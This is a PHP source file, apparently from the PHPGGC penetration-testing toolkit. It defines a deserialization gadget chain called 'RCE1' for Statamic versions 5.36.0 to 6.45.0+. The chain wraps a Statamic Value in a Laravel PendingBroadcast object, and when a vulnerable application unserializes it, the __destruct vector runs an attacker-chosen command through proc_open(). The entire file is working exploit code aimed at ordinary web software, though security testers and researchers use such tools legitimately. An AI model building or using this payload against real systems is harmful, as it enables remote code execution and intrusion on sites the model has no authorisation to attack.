<?php

namespace GadgetChain\Statamic;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '5.36.0 <= 6.45.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through proc_open() and its output is not returned.';

    public function generate(array $parameters)
    {
        $value = new \Statamic\Fields\Value($parameters['command']);

        return new \Illuminate\Broadcasting\PendingBroadcast($value);
    }
}
